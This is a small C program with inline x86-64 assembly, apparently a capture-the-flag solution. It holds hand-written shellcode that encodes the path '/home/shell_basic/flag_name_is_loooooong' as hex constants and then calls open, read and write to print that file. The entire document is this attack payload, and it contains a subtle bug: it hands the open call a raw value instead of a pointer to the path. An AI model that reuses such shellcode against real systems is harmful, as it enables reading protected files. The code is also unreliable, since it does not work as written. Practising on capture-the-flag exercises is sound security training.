__asm__ (

    ".global run_sh\n"
    "run_sh:\n"
    
    "xor rax, rax\n"
    "push rax\n"

    "mov rax, 0x676e6f6f6f6f6f6f\n"
    "push rax\n"

    "mov rax, 0x6c5f73695f656d61\n"
    "push rax\n"

    "mov rax, 0x6e5f67616c662f63\n"
    "push rax\n"

    "mov rax, 0x697361625f6c6c65\n"
    "push rax\n"

    "mov rax, 0x68732f656d6f682f\n"
    "push rax\n"

    "mov rdi, rax\n"
    "xor rsi, rsi\n"
    "xor rdx, rdx\n"
    "mov rax, 0x02\n"
    "syscall\n"

    "mov rdi, rax\n"
    "sub rsp, 0x30\n"
    "mov rsi, rsp\n"
    "mov rdx, 0x30\n"
    "mov rax, 0x0\n"
    "syscall\n"

    "mov rdi, 1\n"
    "mov rax, 0x01\n"
    "syscall\n"
);

void run_sh();

int main() { run_sh(); }